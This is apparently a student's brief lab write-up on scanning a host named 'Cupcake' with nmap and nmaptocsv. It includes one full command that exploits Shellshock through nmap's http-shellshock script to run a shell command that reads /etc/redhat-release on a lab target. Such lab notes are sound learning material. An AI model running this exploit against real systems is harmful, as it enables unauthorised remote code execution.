I used the `-sV` flag in nmap to determine the version of the service exposed by Cupcake.

I used the `-o` flag when using nmaptocsv to send it to an output. Used `-d ','` to set the delimiter to a comma. 

For remote code execution, I used http-shellshock. The exact command I used was: `sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/cat /etc/redhat-release" 10.0.5.23`